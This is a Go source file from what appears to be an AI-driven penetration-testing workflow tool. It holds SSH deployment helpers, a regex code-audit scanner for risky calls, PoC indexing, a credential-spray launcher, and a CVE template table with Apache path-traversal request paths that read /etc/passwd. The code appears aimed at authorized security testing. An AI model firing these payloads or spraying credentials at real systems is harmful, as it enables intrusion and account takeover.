	runCtx, cancel := context.WithTimeout(ctx, time.Duration(timeoutSeconds)*time.Second)
	defer cancel()
	args := []string{"-i", keyPath, "-F", "NUL", "-o", "BatchMode=yes", "-o", "ConnectTimeout=10", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=NUL", username + "@" + host, remote}
	cmd := exec.CommandContext(runCtx, "ssh", args...)
	cmd.Env = externalToolEnv()
	stdout := &limitedBuffer{limit: 1 << 20}
	stderr := &limitedBuffer{limit: 64 << 10}
	cmd.Stdout = stdout
	cmd.Stderr = stderr
	err := cmd.Run()
	exitCode := 0
	if err != nil {
		exitCode = 1
		var exitErr *exec.ExitError
		if errors.As(err, &exitErr) {
			exitCode = exitErr.ExitCode()
		}
	}
	status := "ok"
	if exitCode != 0 {
		status = "error"
	}
	return toJSON(map[string]any{"tool": "deploy_container", "host": host, "container": containerName, "host_port": hostPort, "image": image, "status": status, "exit_code": exitCode, "stdout": string(stdout.Bytes()), "stderr": string(stderr.Bytes())})
}

func checkDevEnvironment(workspace, pythonPath string, port int) map[string]any {
	info, err := os.Stat(workspace)
	if err != nil || !info.IsDir() {
		return map[string]any{"tool": "dev_environment_check", "status": "fail", "error": "workspace is not a directory"}
	}
	if pythonPath == "" {
		pythonPath = filepath.Join(workspace, ".venv", "Scripts", "python.exe")
		if runtime.GOOS != "windows" {
			pythonPath = filepath.Join(workspace, ".venv", "bin", "python")
		}
	}
	checks := []map[string]any{}
	add := func(name, status, detail string) {
		checks = append(checks, map[string]any{"name": name, "status": status, "detail": detail})
	}
	if _, err := os.Stat(pythonPath); err == nil {
		add("python", "pass", pythonPath)
	} else {
		add("python", "fail", "missing "+pythonPath)
	}
	if _, err := os.Stat(filepath.Join(workspace, "requirements.txt")); err == nil {
		add("requirements", "pass", "requirements.txt")
	} else {
		add("requirements", "warn", "requirements.txt missing")
	}
	if _, err := os.Stat(pythonPath); err == nil {
		cmd := exec.Command(pythonPath, "-c", "import flask, pytest; print('ok')")
		cmd.Dir = workspace
		out, runErr := cmd.CombinedOutput()
		if runErr != nil {
			add("imports", "fail", strings.TrimSpace(string(out)))
		} else {
			add("imports", "pass", strings.TrimSpace(string(out)))
		}
	}
	if port <= 0 {
		port = 5000
	}
	conn, dialErr := net.DialTimeout("tcp", fmt.Sprintf("127.0.0.1:%d", port), 800*time.Millisecond)
	if dialErr == nil {
		conn.Close()
		add("port", "warn", fmt.Sprintf("port %d already in use", port))
	} else {
		add("port", "pass", fmt.Sprintf("port %d free", port))
	}
	status := "pass"
	for _, c := range checks {
		if c["status"] == "fail" {
			status = "fail"
		}
	}
	return map[string]any{"tool": "dev_environment_check", "workspace": workspace, "python": pythonPath, "status": status, "checks": checks}
}

func verifyVisualEvidence(reportPath string, allowNone bool, minWidth, minHeight int) map[string]any {
	data, err := os.ReadFile(reportPath)
	if err != nil {
		return map[string]any{"tool": "visual_evidence_verify", "status": "fail", "error": err.Error()}
	}
	re := regexp.MustCompile(`!\[[^\]]*\]\(([^)]+)\)`)
	matches := re.FindAllStringSubmatch(string(data), -1)
	if len(matches) == 0 {
		status := "fail"
		if allowNone {
			status = "pass"
		}
		return map[string]any{"tool": "visual_evidence_verify", "status": status, "images": 0, "allow_none": allowNone, "error": "no Markdown image evidence"}
	}
	if minWidth <= 0 {
		minWidth = 320
	}
	if minHeight <= 0 {
		minHeight = 240
	}
	baseDir := filepath.Dir(reportPath)
	results := []map[string]any{}
	status := "pass"
	for _, m := range matches {
		raw := strings.TrimSpace(m[1])
		raw = strings.Trim(raw, "<>")
		if i := strings.IndexAny(raw, " \t"); i >= 0 {
			raw = raw[:i]
		}
		path := raw
		if !filepath.IsAbs(path) {
			path = filepath.Join(baseDir, path)
		}
		path = filepath.Clean(path)
		item := map[string]any{"path": path}
		file, openErr := os.Open(path)
		if openErr != nil {
			item["status"] = "missing"
			item["error"] = openErr.Error()
			status = "fail"
			results = append(results, item)
			continue
		}
		img, _, decodeErr := image.Decode(file)
		file.Close()
		if decodeErr != nil {
			item["status"] = "invalid"
			item["error"] = decodeErr.Error()
			status = "fail"
			results = append(results, item)
			continue
		}
		w, h := img.Bounds().Dx(), img.Bounds().Dy()
		item["width"] = w
		item["height"] = h
		if w < minWidth || h < minHeight {
			item["status"] = "too_small"
			status = "fail"
		} else {
			item["status"] = "valid"
		}
		results = append(results, item)
	}
	return map[string]any{"tool": "visual_evidence_verify", "status": status, "report": reportPath, "images": len(results), "results": results}
}

func auditVisual(imagePath string, minWidth, minHeight int) map[string]any {
	if !filepath.IsAbs(imagePath) {
		return map[string]any{"error": "image_path must be absolute"}
	}
	file, err := os.Open(imagePath)
	if err != nil {
		return map[string]any{"error": err.Error()}
	}
	defer file.Close()
	img, format, err := image.Decode(file)
	if err != nil {
		return map[string]any{"error": "decode: " + err.Error()}
	}
	bounds := img.Bounds()
	w, h := bounds.Dx(), bounds.Dy()
	if minWidth <= 0 {
		minWidth = 320
	}
	if minHeight <= 0 {
		minHeight = 480
	}
	total := 0
	blank := 0
	sum := 0.0
	colors := map[uint32]bool{}
	for y := bounds.Min.Y; y < bounds.Max.Y; y += 4 {
		for x := bounds.Min.X; x < bounds.Max.X; x += 4 {
			r, g, b, _ := img.At(x, y).RGBA()
			rr, gg, bb := int(r>>8), int(g>>8), int(b>>8)
			total++
			sum += float64(rr+gg+bb) / 3
			if rr > 245 && gg > 245 && bb > 245 {
				blank++
			}
			colors[uint32(rr)<<16|uint32(gg)<<8|uint32(bb)] = true
		}
	}
	mean := 0.0
	if total > 0 {
		mean = sum / float64(total)
	}
	blankRatio := 0.0
	if total > 0 {
		blankRatio = float64(blank) / float64(total)
	}
	warnings := []string{}
	if w < minWidth {
		warnings = append(warnings, "width below minimum")
	}
	if h < minHeight {
		warnings = append(warnings, "height below minimum")
	}
	if blankRatio > 0.98 {
		warnings = append(warnings, "image appears blank")
	}
	if mean < 10 {
		warnings = append(warnings, "image appears too dark")
	}
	return map[string]any{"tool": "visual_audit", "path": imagePath, "format": format, "width": w, "height": h, "aspect_ratio": fmt.Sprintf("%.2f", float64(w)/float64(h)), "mean_brightness": math.Round(mean*10) / 10, "sampled_colors": len(colors), "blank_ratio": math.Round(blankRatio*1000) / 1000, "warnings": warnings}
}

func rankCandidates(product, version string, candidates, codeFindings []map[string]any, endpoints, params []string, limit int) map[string]any {
	if limit <= 0 {
		limit = 20
	}
	ranked := []map[string]any{}
	for _, candidate := range candidates {
		text := strings.ToLower(fmt.Sprint(candidate))
		score := 0
		evidence := []string{}
		if strings.TrimSpace(version) != "" && strings.Contains(text, strings.ToLower(version)) {
			score += 5
			evidence = append(evidence, "version match")
		}
		if cve, ok := candidate["cve"].(string); ok && cve != "" {
			score += 3
			evidence = append(evidence, "cve "+cve)
		}
		if _, ok := candidate["template"]; ok {
			score += 2
			evidence = append(evidence, "nuclei template available")
		}
		if _, ok := candidate["poc"]; ok {
			score += 3
			evidence = append(evidence, "local PoC available")
		}
		ranked = append(ranked, map[string]any{"candidate": candidate, "score": score, "evidence": evidence})
	}
	for _, finding := range codeFindings {
		text := strings.ToLower(fmt.Sprint(finding))
		score := 0
		evidence := []string{}
		severity := strings.ToLower(fmt.Sprint(finding["severity"]))
		if severity == "high" {
			score += 4
		} else if severity == "medium" {
			score += 2
		}
		if score > 0 {
			evidence = append(evidence, "white-box "+fmt.Sprint(finding["rule"]))
		}
		for _, term := range append(endpoints, params...) {
			if strings.TrimSpace(term) != "" && strings.Contains(text, strings.ToLower(term)) {
				score += 2
				evidence = append(evidence, "endpoint/param "+term)
			}
		}
		if score > 0 {
			ranked = append(ranked, map[string]any{"candidate": finding, "score": score, "evidence": evidence, "source": "code-audit"})
		}
	}
	sort.Slice(ranked, func(i, j int) bool { return ranked[i]["score"].(int) > ranked[j]["score"].(int) })
	if len(ranked) > limit {
		ranked = ranked[:limit]
	}
	for _, item := range ranked {
		score := item["score"].(int)
		confidence := "low"
		if score >= 8 {
			confidence = "high"
		} else if score >= 4 {
			confidence = "medium"
		}
		item["confidence"] = confidence
		item["verification_plan"] = []string{"confirm asset product/version", "run read-only PoC against authorized endpoint", "record request/response evidence", "validate impact with EXP only after PoC confirmed"}
	}
	return map[string]any{"tool": "candidate_rank", "product": product, "version": version, "count": len(ranked), "ranked": ranked, "note": "Ranking is prioritization, not confirmation."}
}

type codeAuditRule struct {
	Name     string
	Severity string
	Pattern  string
}

var codeAuditRules = []codeAuditRule{
	{"sql-concatenation", "high", `(?i)(execute|executemany|query)\s*\([^\n]*(\+|%|f"|f'|\.format\()`},
	{"command-execution", "high", `(?i)(os\.system|subprocess\.(run|Popen|call)|child_process\.(exec|spawn)|Runtime\.getRuntime|ProcessBuilder|system\s*\(|exec\s*\()`},
	{"unsafe-deserialization", "high", `(?i)(pickle\.loads|yaml\.load\s*\([^,)]*\)|ObjectInputStream|readObject\s*\(|unserialize\s*\()`},
	{"ssrf-outbound", "medium", `(?i)(requests\.(get|post)|httpx\.(get|post)|urllib\.request|axios\.(get|post)|fetch)\s*\([^\n]*(url|target|host|next|redirect)`},
	{"file-path", "medium", `(?i)(open\s*\([^\n]*(request|params|input|filename|path)|send_file\s*\(|readfile\s*\()`},
	{"hardcoded-secret", "medium", `(?i)(password|secret|api[_-]?key|token)\s*[:=]\s*["'][^"']{4,}["']`},
	{"route", "info", `(?i)(@app\.(route|get|post)|@router\.(get|post)|app\.(get|post)\s*\(|@(Get|Post|Request)Mapping)`},
}

func scanCodeAudit(root string, maxFiles, limit int) map[string]any {
	if maxFiles <= 0 {
		maxFiles = 500
	}
	if limit <= 0 {
		limit = 80
	}
	info, err := os.Stat(root)
	if err != nil || !info.IsDir() {
		return map[string]any{"error": "root must be an existing directory", "findings": []any{}}
	}
	exts := map[string]bool{".py": true, ".js": true, ".ts": true, ".java": true, ".go": true, ".php": true, ".rb": true, ".cs": true, ".kt": true, ".scala": true, ".vue": true}
	files := 0
	findings := []map[string]any{}
	filepath.WalkDir(root, func(path string, entry fs.DirEntry, walkErr error) error {
		if walkErr != nil || files >= maxFiles {
			if walkErr != nil {
				return nil
			}
			return filepath.SkipAll
		}
		if entry.IsDir() {
			name := entry.Name()
			if strings.HasPrefix(name, ".") || name == "node_modules" || name == ".venv" || name == "venv" || name == "vendor" {
				return filepath.SkipDir
			}
			return nil
		}
		if !exts[strings.ToLower(filepath.Ext(path))] {
			return nil
		}
		stat, statErr := entry.Info()
		if statErr != nil || stat.Size() > 512*1024 {
			return nil
		}
		data, readErr := os.ReadFile(path)
		if readErr != nil {
			return nil
		}
		files++
		lines := strings.Split(string(data), "\n")
		for i, line := range lines {
			for _, rule := range codeAuditRules {
				matched, _ := regexp.MatchString(rule.Pattern, line)
				if !matched {
					continue
				}
				if len(findings) < limit {
					findings = append(findings, map[string]any{"file": path, "line": i + 1, "rule": rule.Name, "severity": rule.Severity, "evidence": strings.TrimSpace(line)})
				}
			}
		}
		return nil
	})
	return map[string]any{"tool": "code_audit_scan", "root": root, "files_scanned": files, "count": len(findings), "findings": findings, "note": "Candidates only; validate with black-box/white-box evidence before confirmed."}
}

func pocSearchRoots() []string {
	roots := []string{}
	for _, env := range []string{"GOFLOW_WORKSPACE_ROOT", "GOFLOW_DATA_ROOT"} {
		if root := strings.TrimSpace(os.Getenv(env)); root != "" {
			roots = append(roots, filepath.Join(root, "pocs"), filepath.Join(root, "scripts"))
		}
	}
	if cwd, err := os.Getwd(); err == nil {
		roots = append(roots, filepath.Join(cwd, "pocs"), filepath.Join(cwd, "scripts"))
	}
	return roots
}

func indexPOCs(cve, product, query string, limit int) map[string]any {
	if limit <= 0 {
		limit = 20
	}
	terms := []string{}
	for _, term := range []string{cve, product, query} {
		if strings.TrimSpace(term) != "" {
			terms = append(terms, strings.ToLower(strings.TrimSpace(term)))
		}
	}
	seen := map[string]bool{}
	matches := []map[string]any{}
	for _, root := range pocSearchRoots() {
		filepath.WalkDir(root, func(path string, entry fs.DirEntry, err error) error {
			if err != nil || entry.IsDir() || seen[path] {
				return nil
			}
			ext := strings.ToLower(filepath.Ext(path))
			if ext != ".py" && ext != ".sh" && ext != ".yaml" && ext != ".yml" && ext != ".md" {
				return nil
			}
			data, readErr := os.ReadFile(path)
			if readErr != nil {
				return nil
			}
			text := strings.ToLower(string(data))
			score := 0
			for _, term := range terms {
				if strings.Contains(text, term) {
					score++
				}
			}
			if len(terms) > 0 && score == 0 {
				return nil
			}
			seen[path] = true
			matches = append(matches, map[string]any{"path": path, "type": strings.TrimPrefix(ext, "."), "size": len(data), "match_score": score})
			return nil
		})
	}
	sort.Slice(matches, func(i, j int) bool { return matches[i]["match_score"].(int) > matches[j]["match_score"].(int) })
	if len(matches) > limit {
		matches = matches[:limit]
	}
	return map[string]any{"tool": "poc_index", "cve": cve, "product": product, "query": query, "count": len(matches), "pocs": matches}
}

func runCostReport(limit int) (string, error) {
	root := strings.TrimSpace(os.Getenv("GOFLOW_DATA_ROOT"))
	if root == "" {
		root, _ = os.Getwd()
	}
	path := filepath.Join(root, ".goflow", "cost-ledger.jsonl")
	data, err := os.ReadFile(path)
	if err != nil {
		return "", err
	}
	type agg struct {
		Count  int
		Cost   float64
		Gross  int
		Cached int
		Saved  float64
	}
	byName := map[string]*agg{}
	total := &agg{}
	for _, line := range strings.Split(string(data), "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		var row map[string]any
		if json.Unmarshal([]byte(line), &row) != nil {
			continue
		}
		name := strings.TrimSpace(fmt.Sprint(row["name"]))
		if name == "" {
			name = "unknown"
		}
		item := byName[name]
		if item == nil {
			item = &agg{}
			byName[name] = item
		}
		item.Count++
		total.Count++
		if v, ok := row["cost"].(float64); ok {
			item.Cost += v
			total.Cost += v
		}
		if v, ok := row["gross_prompt_tokens"].(float64); ok {
			item.Gross += int(v)
			total.Gross += int(v)
		}
		if v, ok := row["cached_tokens"].(float64); ok {
			item.Cached += int(v)
			total.Cached += int(v)
		}
		if v, ok := row["saved_cost"].(float64); ok {
			item.Saved += v
			total.Saved += v
		}
	}
	names := make([]string, 0, len(byName))
	for name := range byName {
		names = append(names, name)
	}
	sort.Strings(names)
	rows := []map[string]any{}
	for _, name := range names {
		item := byName[name]
		rows = append(rows, map[string]any{"name": name, "runs": item.Count, "cost": roundCost(item.Cost), "gross_tokens": item.Gross, "cached_tokens": item.Cached, "saved_cost": roundCost(item.Saved)})
	}
	if limit <= 0 || limit > 100 {
		limit = 20
	}
	if len(rows) > limit {
		rows = rows[len(rows)-limit:]
	}
	return toJSON(map[string]any{"tool": "cost_report", "path": path, "runs": total.Count, "total_cost": roundCost(total.Cost), "gross_tokens": total.Gross, "cached_tokens": total.Cached, "saved_cost": roundCost(total.Saved), "by_workflow": rows})
}

func roundCost(value float64) float64 { return float64(int(value*1e6+0.5)) / 1e6 }

func runResearchClaims(topic, path string, claims []map[string]any) (string, error) {
	root := strings.TrimSpace(os.Getenv("GOFLOW_WORKSPACE_ROOT"))
	if root == "" {
		root, _ = os.Getwd()
	}
	resolved := path
	if !filepath.IsAbs(resolved) {
		resolved = filepath.Join(root, path)
	}
	if !strings.HasPrefix(filepath.Clean(resolved), filepath.Clean(root)) {
		return "", fmt.Errorf("path escapes workspace")
	}
	valid := make([]map[string]any, 0, len(claims))
	invalid := 0
	for _, claim := range claims {
		text := strings.TrimSpace(fmt.Sprint(claim["claim"]))
		source := strings.TrimSpace(fmt.Sprint(claim["source_url"]))
		if text == "" || (!strings.HasPrefix(source, "http://") && !strings.HasPrefix(source, "https://")) {
			invalid++
			continue
		}
		item := map[string]any{"claim": text, "source_url": source, "source_type": strings.TrimSpace(fmt.Sprint(claim["source_type"])), "published_at": strings.TrimSpace(fmt.Sprint(claim["published_at"]))}
		if value, ok := claim["confidence"].(float64); ok {
			item["confidence"] = value
		} else {
			item["confidence"] = 0.5
		}
		valid = append(valid, item)
	}
	payload := map[string]any{"topic": topic, "claim_count": len(valid), "invalid_count": invalid, "claims": valid}
	data, _ := json.MarshalIndent(payload, "", "  ")
	_ = os.MkdirAll(filepath.Dir(resolved), 0o755)
	if err := os.WriteFile(resolved, append(data, byte(10)), 0o644); err != nil {
		return "", err
	}
	csvPath := strings.TrimSuffix(resolved, filepath.Ext(resolved)) + ".csv"
	var b strings.Builder
	b.WriteString("claim,source_url,source_type,published_at,confidence\n")
	for _, item := range valid {
		b.WriteString(fmt.Sprintf("%q,%q,%q,%q,%v\n", item["claim"], item["source_url"], item["source_type"], item["published_at"], item["confidence"]))
	}
	_ = os.WriteFile(csvPath, []byte(b.String()), 0o644)
	hash := sha256.Sum256(data)
	return toJSON(map[string]any{"tool": "research_claims", "json_path": path, "csv_path": strings.TrimSuffix(path, filepath.Ext(path)) + ".csv", "valid": len(valid), "invalid": invalid, "sha256": fmt.Sprintf("%x", hash)})
}

func runEvidenceReport(path, title, summary string, findings, evidence, limitations []string) (string, error) {
	root := strings.TrimSpace(os.Getenv("GOFLOW_WORKSPACE_ROOT"))
	if root == "" {
		root, _ = os.Getwd()
	}
	resolved := path
	if !filepath.IsAbs(resolved) {
		resolved = filepath.Join(root, path)
	}
	if !strings.HasPrefix(filepath.Clean(resolved), filepath.Clean(root)) {
		return "", fmt.Errorf("path escapes workspace")
	}
	var b strings.Builder
	b.WriteString("# " + title + "\n\n")
	if strings.TrimSpace(summary) != "" {
		b.WriteString("## 摘要\n\n" + summary + "\n\n")
	}
	b.WriteString("## 发现\n\n")
	if len(findings) == 0 {
		b.WriteString("- 无\n")
	}
	for _, item := range findings {
		b.WriteString("- " + item + "\n")
	}
	b.WriteString("\n## 证据\n\n")
	if len(evidence) == 0 {
		b.WriteString("- 无\n")
	}
	for _, item := range evidence {
		b.WriteString("- " + item + "\n")
	}
	b.WriteString("\n## 限制\n\n")
	if len(limitations) == 0 {
		b.WriteString("- 无\n")
	}
	for _, item := range limitations {
		b.WriteString("- " + item + "\n")
	}
	_ = os.MkdirAll(filepath.Dir(resolved), 0o755)
	content := b.String()
	hash := sha256.Sum256([]byte(content))
	if err := os.WriteFile(resolved, []byte(content), 0o644); err != nil {
		return "", err
	}
	return toJSON(map[string]any{"tool": "evidence_report", "path": path, "bytes": len(content), "sha256": fmt.Sprintf("%x", hash), "sections": []string{"摘要", "发现", "证据", "限制"}})
}

func runContextCompress(path, text string, maxChars int) (string, error) {
	if strings.TrimSpace(text) == "" && strings.TrimSpace(path) != "" {
		root := strings.TrimSpace(os.Getenv("GOFLOW_WORKSPACE_ROOT"))
		if root == "" {
			root, _ = os.Getwd()
		}
		resolved := path
		if !filepath.IsAbs(resolved) {
			resolved = filepath.Join(root, path)
		}
		data, err := os.ReadFile(resolved)
		if err != nil {
			return "", err
		}
		text = string(data)
	}
	if strings.TrimSpace(text) == "" {
		return "", fmt.Errorf("path or text is required")
	}
	if maxChars < 500 {
		maxChars = 4000
	}
	if maxChars > 20000 {
		maxChars = 20000
	}
	lines := strings.Split(text, "\n")
	keep := make([]string, 0, 200)
	seen := map[string]int{}
	for _, line := range lines {
		trimmed := strings.TrimSpace(line)
		if trimmed == "" {
			continue
		}
		if seen[trimmed] >= 3 {
			continue
		}
		seen[trimmed]++
		if strings.Contains(strings.ToLower(trimmed), "error") || strings.Contains(strings.ToLower(trimmed), "failed") || strings.Contains(strings.ToLower(trimmed), "warn") || len(keep) < 80 {
			keep = append(keep, line)
		}
	}
	compressed := strings.Join(keep, "\n")
	truncated := false
	if len(compressed) > maxChars {
		head := maxChars * 2 / 3
		tail := maxChars - head
		compressed = compressed[:head] + "\n...[compressed]...\n" + compressed[len(compressed)-tail:]
		truncated = true
	}
	hash := sha256.Sum256([]byte(text))
	return toJSON(map[string]any{"tool": "context_compress", "original_chars": len(text), "compressed_chars": len(compressed), "truncated": truncated, "sha256": fmt.Sprintf("%x", hash), "text": compressed})
}

func runCVETemplateLayer(cve, product, version string) (string, error) {
	cve = strings.ToUpper(strings.TrimSpace(cve))
	if cve == "" {
		return "", fmt.Errorf("cve is required")
	}
	known := map[string]map[string]any{
		"CVE-2021-41773": {"family": "apache-path-traversal", "cwe": "CWE-22", "method": "GET", "target_path": "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd", "marker": "root:x:0:0:", "negative_control": "/cgi-bin/../../../../etc/passwd without double encoding"},
		"CVE-2021-42013": {"family": "apache-path-traversal", "cwe": "CWE-22", "method": "GET", "target_path": "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd", "marker": "root:x:0:0:", "negative_control": "normal / path returns app content, not passwd"},
	}
	if template, ok := known[cve]; ok {
		return toJSON(map[string]any{"tool": "cve_template_layer", "cve": cve, "product": product, "version": version, "layer": "known_cve", "template": template, "strategy": "reuse_template_with_asset_adaptation", "require_negative_control": true})
	}
	return toJSON(map[string]any{"tool": "cve_template_layer", "cve": cve, "product": product, "version": version, "layer": "llm_generated", "strategy": "generate_minimal_readonly_poc_then_negative_control", "require_negative_control": true, "template": map[string]any{"family": "generic-cve", "method": "GET", "marker": "observable-differential", "negative_control": "same request against a known-clean path must not match"}})
}

func runFailureClassify(message, contextText string) (string, error) {
	text := strings.ToLower(message + " " + contextText)
	category, action := "UNKNOWN", "inspect_evidence"
	retryable := false
	switch {
	case strings.Contains(text, "context deadline") || strings.Contains(text, "timeout") || strings.Contains(text, "connection reset") || strings.Contains(text, "tls handshake"):
		category, action, retryable = "NETWORK", "retry_with_backoff", true
	case strings.Contains(text, "connection refused") || strings.Contains(text, "no route to host") || strings.Contains(text, "unreachable") || strings.Contains(text, "i/o timeout"):
		category, action, retryable = "TARGET_UNREACHABLE", "check_target_then_retry", true
	case strings.Contains(text, "401") || strings.Contains(text, "403") || strings.Contains(text, "unauthorized") || strings.Contains(text, "permission denied") || strings.Contains(text, "authentication"):
		category, action, retryable = "AUTH", "fix_credentials_or_scope", false
	case strings.Contains(text, "executable file not found") || strings.Contains(text, "not found") && strings.Contains(text, "tool") || strings.Contains(text, "nuclei.exe failed") || strings.Contains(text, "no such file"):
		category, action, retryable = "TOOL_MISSING", "install_or_configure_tool", false
	case strings.Contains(text, "missing") || strings.Contains(text, "required") || strings.Contains(text, "target_id") || strings.Contains(text, "logs/"):
		category, action, retryable = "INPUT_MISSING", "prepare_input_or_fixture", false
	case strings.Contains(text, "402") || strings.Contains(text, "insufficient balance") || strings.Contains(text, "rate limit") || strings.Contains(text, "model"):
		category, action, retryable = "MODEL", "switch_model_or_wait_budget", true
	case strings.Contains(text, "policy") || strings.Contains(text, "authorized_scope") || strings.Contains(text, "approval"):
		category, action, retryable = "POLICY", "request_scope_or_approval", false
	case strings.Contains(text, "workspace") || strings.Contains(text, "mutation") || strings.Contains(text, "environment"):
		category, action, retryable = "ENVIRONMENT", "fix_workspace_or_preflight", false
	}
	return toJSON(map[string]any{"tool": "failure_classify", "category": category, "retryable": retryable, "recommended_action": action, "message": message})
}

func rootOrCwd() string {
	root := strings.TrimSpace(os.Getenv("GOFLOW_DATA_ROOT"))
	if root == "" {
		root, _ = os.Getwd()
	}
	return root
}

func runExternalPython(root, scriptName string, input map[string]any, label string) (string, error) {
	script := filepath.Join(root, filepath.FromSlash(scriptName))
	if _, err := os.Stat(script); err != nil {
		return "", fmt.Errorf("%s not found under %s", scriptName, root)
	}
	python := strings.TrimSpace(os.Getenv("GOFLOW_PYTHON"))
	if python == "" {
		python = defaultExternalPython()
	}
	data, _ := json.Marshal(input)
	cmd := exec.CommandContext(context.Background(), python, script)
	cmd.Dir = root
	cmd.Env = externalToolEnv()
	cmd.Stdin = strings.NewReader(string(data))
	out, err := cmd.CombinedOutput()
	if err != nil {
		return "", fmt.Errorf("%s: %w: %s", label, err, strings.TrimSpace(string(out)))
	}
	return strings.TrimSpace(string(out)), nil
}

func defaultExternalPython() string {
	if runtime.GOOS == "windows" {
		return "python"
	}
	return "python3"
}

func runRenderReportDocx(markdownPath, outputPath, title, subtitle string) (string, error) {
	root := rootOrCwd()
	script := filepath.Join(root, "scripts", "markdown_to_docx.py")
	if _, err := os.Stat(script); err != nil {
		return "", fmt.Errorf("markdown_to_docx.py not found under %s", root)
	}
	workspace := strings.TrimSpace(os.Getenv("GOFLOW_WORKSPACE_ROOT"))
	if workspace == "" {
		workspace = root
	}
	md := markdownPath
	if !filepath.IsAbs(md) {
		md = filepath.Join(workspace, md)
	}
	out := outputPath
	if !filepath.IsAbs(out) {
		out = filepath.Join(workspace, out)
	}
	if _, err := os.Stat(md); err != nil {
		return "", fmt.Errorf("markdown not found: %w", err)
	}
	python := strings.TrimSpace(os.Getenv("GOFLOW_PYTHON"))
	if python == "" {
		python = defaultExternalPython()
	}
	args := []string{script, md, out}
	if strings.TrimSpace(title) != "" {
		args = append(args, title)
	}
	if strings.TrimSpace(subtitle) != "" {
		args = append(args, subtitle)
	}
	cmd := exec.CommandContext(context.Background(), python, args...)
	cmd.Dir = root
	cmd.Env = externalToolEnv()
	raw, err := cmd.CombinedOutput()
	if err != nil {
		if strings.Contains(string(raw), "No module named 'docx'") || strings.Contains(string(raw), "No module named \"docx\"") {
			if fallbackErr := writeFallbackReportDocx(md, out, title, subtitle); fallbackErr == nil {
				info, _ := os.Stat(out)
				return toJSON(map[string]any{"tool": "render_report_docx", "markdown_path": markdownPath, "output_path": outputPath, "bytes": info.Size(), "status": "ok", "toc_updated": false, "renderer": "go-fallback"})
			}
		}
		return "", fmt.Errorf("render docx: %w: %s", err, strings.TrimSpace(string(raw)))
	}
	tocUpdated := updateWordTOC(out)
	info, _ := os.Stat(out)
	return toJSON(map[string]any{"tool": "render_report_docx", "markdown_path": markdownPath, "output_path": outputPath, "bytes": info.Size(), "status": "ok", "toc_updated": tocUpdated})
}

// writeFallbackReportDocx keeps report rendering usable on minimal Linux
// installs where python-docx is unavailable. It writes a small valid OOXML
// document with one paragraph per Markdown line.
func writeFallbackReportDocx(mdPath, outPath, title, subtitle string) error {
	data, err := os.ReadFile(mdPath)
	if err != nil {
		return err
	}
	var paragraphs strings.Builder
	lines := strings.Split(strings.ReplaceAll(string(data), "\r\n", "\n"), "\n")
	if strings.TrimSpace(title) != "" {
		lines = append([]string{"# " + title}, lines...)
	}
	if strings.TrimSpace(subtitle) != "" {
		lines = append([]string{subtitle}, lines...)
	}
	for _, line := range lines {
		text := strings.TrimSpace(line)
		text = strings.TrimLeft(text, "#>-* \t")
		if text == "" {
			continue
		}
		escaped := xmlEscapeText(text)
		paragraphs.WriteString(`<w:p><w:r><w:t xml:space="preserve">` + escaped + `</w:t></w:r></w:p>`)
	}
	if paragraphs.Len() == 0 {
		paragraphs.WriteString(`<w:p><w:r><w:t>GoFlow report</w:t></w:r></w:p>`)
	}
	document := `<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>` + paragraphs.String() + `</w:body></w:document>`
	contentTypes := `<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>`
	rels := `<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>`
	if err := os.MkdirAll(filepath.Dir(outPath), 0o755); err != nil {
		return err
	}
	file, err := os.Create(outPath)
	if err != nil {
		return err
	}
	defer file.Close()
	zw := zip.NewWriter(file)
	for name, content := range map[string]string{"[Content_Types].xml": contentTypes, "_rels/.rels": rels, "word/document.xml": document} {
		w, err := zw.Create(name)
		if err != nil {
			return err
		}
		if _, err := w.Write([]byte(content)); err != nil {
			return err
		}
	}
	return zw.Close()
}

func xmlEscapeText(value string) string {
	var b strings.Builder
	_ = xml.EscapeText(&b, []byte(value))
	return b.String()
}

func updateWordTOC(path string) bool {
	escaped := strings.ReplaceAll(path, "'", "''")
	script := "$ErrorActionPreference='Stop'; $w=New-Object -ComObject Word.Application; $w.Visible=$false; $w.DisplayAlerts=0; $d=$w.Documents.Open('" + escaped + "'); $d.Fields.Update(); if($d.TablesOfContents.Count -gt 0){$d.TablesOfContents.Item(1).Update()}; $d.Save(); $d.Close(); try{$w.Quit()}catch{}; exit 0"
	ctx, cancel := context.WithTimeout(context.Background(), 60*time.Second)
	defer cancel()
	cmd := exec.CommandContext(ctx, "powershell.exe", "-NoProfile", "-Command", script)
	if err := cmd.Run(); err != nil {
		return false
	}
	return true
}

func runCredentialSpray(input map[string]any) (string, error) {
	root := strings.TrimSpace(os.Getenv("GOFLOW_DATA_ROOT"))
	if root == "" {
		root, _ = os.Getwd()
	}
	script := filepath.Join(root, "scripts", "credential_spray.py")
	if _, err := os.Stat(script); err != nil {
		return "", fmt.Errorf("credential_spray.py not found under %s", root)
	}
	python := strings.TrimSpace(os.Getenv("GOFLOW_PYTHON"))
	if python == "" {
		python = "python"
	}
	data, _ := json.Marshal(input)
	cmd := exec.CommandContext(context.Background(), python, script)
	cmd.Dir = root
	cmd.Env = externalToolEnv()
	cmd.Stdin = strings.NewReader(string(data))
	out, err := cmd.CombinedOutput()
	if err != nil {
		return "", fmt.Errorf("credential spray: %w: %s", err, strings.TrimSpace(string(out)))
	}
	return strings.TrimSpace(string(out)), nil
}

func runTaskProfile(request, targetID string) (string, error) {
	text := strings.ToLower(request)
	has := func(words ...string) bool {
		for _, w := range words {
			if strings.Contains(text, strings.ToLower(w)) {
				return true
			}
		}
		return false
	}
	domain := "development"
	if has("cve", "漏洞", "渗透", "exploit", "红队", "poc", "nuclei") {
		domain = "red_team"
